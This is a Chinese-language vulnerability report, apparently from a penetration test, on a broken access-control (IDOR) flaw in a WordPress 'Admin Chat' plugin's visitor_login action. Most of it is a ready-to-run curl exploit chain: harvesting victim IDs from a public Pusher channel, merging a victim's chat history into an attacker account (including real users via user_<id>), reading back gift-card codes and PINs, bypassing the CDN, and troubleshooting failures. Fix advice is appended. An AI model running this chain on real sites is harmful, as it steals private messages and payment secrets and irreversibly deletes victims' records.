# WordPress Admin Chat 插件 visitor_login 跨身份合并（guest_visitor_id 无归属/无前缀校验）

## 结论
- 类型：水平越权 / 对象级归属校验缺失（IDOR / broken access control），不是完全未授权。
- 根因：`wp_ajax_nopriv_visitor_login` 在登录成功时，把 **请求体里前端传来的** `guest_visitor_id`
  所对应的全部聊天消息并入当前登录账号（把消息的 `visitor_id` 改写为 `user_<uid>`），
  却不校验该 `guest_visitor_id` 是否等于本次登录会话自己的
  `admin_chat_guest_identity` cookie（形如 `visitor_<32hex>.<HMAC>`），
  **也不校验它的身份类型**——既接受匿名 `visitor_<32hex>`，也接受登录用户的持久身份 `user_<wp_id>`。
- 影响：任一已注册低权用户（`subscriber`）只要掌握一个他人 `visitor_id`，即可把对方聊天历史
  "搬"到自己账号名下并长期读取；匿名访客可在聊天里上传卡面图片，消息常含
  礼品卡品牌/面额/卡号/PIN、加密货币收款地址与 `wp-content/uploads/...` 图片直链。
  真实登录用户的 `user_<wp_id>` 同样可被合并 ⇒ 无需受害者任何凭据即可窃取正常用户的历史。
- 破坏性：合并是**单向 UPDATE 移动**（不是拷贝），受害者自己再查为空且不可恢复。
- 与同插件其它 action 的关系：`admin_chat_get_seo_metrics` 是**垂直**越权（缺 current_user_can），
  本条是**水平**越权（缺对象归属校验），两者根因不同，不能互推。

## 前置条件
1. 目标为 WordPress，装有不校验归属的 Admin Chat 插件，注册了这些 admin-ajax 动作：
   - `wp_ajax_nopriv_visitor_login`（匿名可调，登录 + 身份合并）
   - `wp_ajax_nopriv_visitor_chat_send`（访客发消息/上传图片）
   - `wp_ajax_admin_chat_visitor_load_history`（登录态读某 visitor 的历史）
2. 站点开放注册，攻击者可自持任一 `subscriber` 账号；或已有一组有效低权凭据。
3. 受害 `visitor_id` 的获取途径（任一即可）：
   - 公开 Pusher 频道 `admin-channel` 的 `visitor-activity` 事件直接广播
     `visitor_id = user_<wp_id>`（登录用户）或 `visitor_<32hex>`（匿名访客），无需受害者凭据；
   - 已知/可枚举的 `user_<wp_user_id>`；
   - 若曾拿到受害者会话，`/chat/` 的 `Set-Cookie: admin_chat_guest_identity=...` 里就是它。
4. 关键认知：`admin_chat_guest_identity` cookie 由 `/chat/` 自动下发给任何匿名访客，
   它只是身份标识，服务端**没有**把它当作合并操作的可信来源。

## 复现步骤（每步都带判据）

### 0) 准备两个互不相干的 cookie jar
`cj_A.txt`（受害者/匿名身份 A）、`cj_B.txt`（攻击者登录用会话 B），全程 `-c/-b` 成对使用，
不要复用同一个 jar —— 否则 B 自带 A 的身份，就看不出合并是"跨身份"的。

### 1) 匿名会话 A：拿自身 visitor_id 与两个 nonce
```bash
curl -sk -c cj_A.txt -o chat.html https://<TARGET>/chat/
grep -oE 'visitor_[0-9a-f]{32}' chat.html | head -n3
grep -oiE '(visitor_login|visitor_chat_send)[^0-9a-f]{0,40}[0-9a-f]{10}' chat.html
```
说明：
- 页面内联 JS 会同时下发 **两个不同的 nonce**：访客动作（`visitor_chat_send` 等）一个、
  `visitor_login` 一个。混用必得 `invalid_nonce`。
- `/chat/` 同时 `Set-Cookie: admin_chat_guest_identity=visitor_<32hex>.<HMAC>`，
  其中 `<32hex>` 就是 A 的 visitor_id。
- nonce 与会话绑定且会轮换，每次现取，不要硬编码。

### 2) 用 A 发一条可识别消息（制造待窃取数据）
```bash
curl -sk -b cj_A.txt -c cj_A.txt -X POST https://<TARGET>/wp-admin/admin-ajax.php \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=visitor_chat_send&_ajax_nonce=<V_NONCE>&user=<NICK>&message=<MARK>&visitor_id=<A_VISITOR_ID>&client_uuid=<UUID>'
```
判据：HTTP 200，`{"success":true,"data":{"visitor_id":"<A_VISITOR_ID>","message":"Message sent successfully"}}`。
可选：证明可读内容含图片地址（卡面/凭证图）：
```bash
curl -sk -b cj_A.txt -X POST https://<TARGET>/wp-admin/admin-ajax.php \
  -F 'action=visitor_chat_send' -F '_ajax_nonce=<V_NONCE>' -F 'image=@probe.png'
# 期望 200 且返回 image_url=https://<TARGET>/wp-content/uploads/<yyyy>/<mm>/xxx.png（匿名可访问）
```

### 3) 阴性对照：另一 subscriber 会话直接读 A 的身份 → 403
```
POST /wp-admin/admin-ajax.php
Cookie: <subscriber 会话>
Content-Type: application/x-www-form-urlencoded

action=admin_chat_visitor_load_history&visitor_id=<A_VISITOR_ID>
```
期望 `403 {"success":false,"data":"Forbidden"}`。
这一步很关键：它证明"身份 cookie 隔离"本身是存在的，后面 200 只能来自合并。

### 4) 关键一步：全新会话 B 登录并指定他人 guest_visitor_id
```bash
curl -sk -c cj_B.txt -o chatB.html https://<TARGET>/chat/
# 记下 B 自己拿到的 visitor_id（应与 A 不同），并取 B 页面的 visitor_login nonce
curl -sk -b cj_B.txt -c cj_B.txt -X POST https://<TARGET>/wp-admin/admin-ajax.php \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=visitor_login&_ajax_nonce=<LOGIN_NONCE>&username=<SUBSCRIBER>&password=<REDACTED>&guest_visitor_id=<A_VISITOR_ID>'
```
判据：HTTP 200，`{"success":true,"data":{"user_id":<UID>,"user_login":"<SUBSCRIBER>","message":"Login successful"}}`。
要点：`guest_visitor_id` 与 B 自己的身份不同，服务端**照单全收**；若目标是已修复版本，
此处应返回错误或把 `guest_visitor_id` 忽略（合并的是 B 自己的访客记录）。

### 5) 回读被吞并的历史
```bash
curl -sk -b cj_B.txt --data 'action=admin_chat_visitor_load_history&visitor_id=user_<UID>' \
  https://<TARGET>/wp-admin/admin-ajax.php
```
判据：HTTP 200，`data.messages[]` 中出现步骤 2 的消息（可对上 `<MARK>`），
且每条消息的 `visitor_id` 已从 `visitor_<32hex>` **改写为** `user_<UID>`。
此时 A 原身份下这些消息已消失（一次性搬移，不是复制）。

## 升级利用：直接把 guest_visitor_id 设为 `user_<wp_id>` 吞并真实登录用户（finding 495）

无需任何受害者会话，也不需要先拿到其匿名 visitor_id：

```bash
# ① 全新匿名 jar，只取 visitor_login 的 nonce（不必先发消息）
curl -sk -c cj_X.txt -o chat.html https://<TARGET>/chat/
N=$(grep -oiE 'visitor_login[^0-9a-f]{0,40}[0-9a-f]{10}' chat.html | grep -oE '[0-9a-f]{10}' | tail -1)

# ② 登录 + 指定受害者的登录用户身份 user_<wp_id>
curl -sk -b cj_X.txt -c cj_X.txt -X POST https://<TARGET>/wp-admin/admin-ajax.php \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=visitor_login&_ajax_nonce=$N&username=<SELF_SUBSCRIBER>&password=<REDACTED>&guest_visitor_id=user_<VICTIM_WP_ID>"
# 判据：200 {"success":true,"data":{"user_id":<SELF_UID>,"message":"Login successful"}}

# ③ 读回自己账号（此时已含受害者全部历史）
curl -sk -b cj_X.txt --data 'action=admin_chat_visitor_load_history&visitor_id=user_<SELF_UID>' \
  https://<TARGET>/wp-admin/admin-ajax.php
# 判据：200，messages 条数 ≈ 原基线 + 受害者全部条数；文本里常直接出现
#       "Redemption Code: <REDACTED> PIN: <REDACTED>"、卡面图 /wp-content/uploads/... URL
```

判据对比（必做）：
- 合并前 `load_history&visitor_id=user_<SELF_UID>` = 自持账号基线条数（本例 9 条）；
- 合并后同请求暴增（本例 335 条）；
- 受害者侧查自己的身份 → `{"success":true,"data":{"messages":[]}}`（被清空，move 语义）。

`user_<wp_id>` 的来源：公开 Pusher 频道 `admin-channel` 的 `visitor-activity` 事件广播
（本例 `user_2` 即一名真实活跃用户，一次请求搬走 335 条、跨度 2026-02-02→2026-11-06，
其中 10 条 Flash Trade 报文含礼品卡兑换码与 PIN，另有 4 条卡面图 URL）；也可按已知 id 试。

## 阴性/证否记录（同目标实测）
- 伪造 `admin_chat_guest_identity=user_2` / `user_11357`（无 HMAC）→ HTTP 200 但 `messages=[]`：
  直接冒充身份 cookie 无效，必须走 visitor_login 合并。
- subscriber 调 `action=admin_chat_load_visitors` → 403 forbidden：该列表接口有权限校验，
  不要指望从它枚举 visitor_id，改用 Pusher 公开频道。

## 判据速查
| 观察 | 含义 |
|---|---|
| 步骤 3 得 403 Forbidden，步骤 5 得 200 + 同样消息 | 归属隔离存在但被合并绕过 → IDOR 成立 |
| 步骤 4 得 200 且 `guest_visitor_id` ≠ B 自身身份 | 服务端未校验 guest_visitor_id 归属 → 根因确认 |
| 步骤 5 messages 中 visitor_id 全为 `user_<攻击者uid>` | 数据确实已被并入攻击者账号 |
| 升级路径 `guest_visitor_id=user_<victim_wp_id>` 得 200 且条数暴增 | 可直接吞并真实登录用户历史，critical |
| 步骤 1 页面存在 `visitor_id` 与两个 nonce | 插件页面/动作在位，可继续 |

## 失败常见原因
1. **步骤 5 仍 403**：可能没登录成功、读的是 `visitor_<hex>` 而消息已被改写为 `user_<uid>`
   （合并后要用 `user_<uid>` 查）；也可能版本已修（校验了 guest_visitor_id）。
2. **`invalid_nonce`**：`visitor_chat_send` 的 nonce 与 `visitor_login` 的 nonce 不同；
   或跨会话/过期复用。用当前 jar 对应页面的 nonce 重取。
3. **登录成功但历史为空**：该 `guest_visitor_id` 不存在，或**已被别的账号合并走**
   （合并是一次性搬移）—— 反过来也可作"是否被抢先"的 oracle。
4. **匿名调 visitor_login 返回 400 `"0"`**：该安装把动作注册成仅登录态（无 nopriv），
   本链失效；此时把目标换成 `admin_chat_visitor_load_history` 直接测归属校验。
5. **CDN/大响应截断或 502**：用 `curl --noproxy '*' --resolve <domain>:443:<origin_ip>` 直连源站，
   Host 头保持业务域名。
6. **拿不到 visitor_id**：确认 Pusher `admin-channel` 的 `visitor-activity`
   事件里的字段名（可能是 `visitor_id` / `visitorId`），并注意 `user_` 前缀是登录用户、
   `visitor_<32hex>` 是匿名访客；`admin_chat_load_visitors` 对 subscriber 是 403，别走这条。
7. **合并后受害者历史消失**：这是设计内行为（单向 UPDATE），不是失败；若评估授权范围不允许
   破坏数据，改用自控 A/B 账号做对照证明。

## 修复建议
- `visitor_login` 不再接受前端传入的 `guest_visitor_id`，改为从服务端会话（HMAC 校验过的
  `admin_chat_guest_identity`）读取待合并的访客身份；
- 若必须由前端传，则强制校验 `guest_visitor_id == cookie 中身份`、**且必须是 `visitor_` 前缀**、
  且该身份未合并过（禁止 `user_<wp_id>` 作为合并源）；
- `admin_chat_visitor_load_history` 必须校验请求的 `visitor_id ∈ {user_<当前uid>} ∪ {当前会话绑定
  的 guest 身份}`；
- 合并只允许发生在"本会话的匿名身份刚刚完成登录"的上下文里，并使用一次性短时 token。
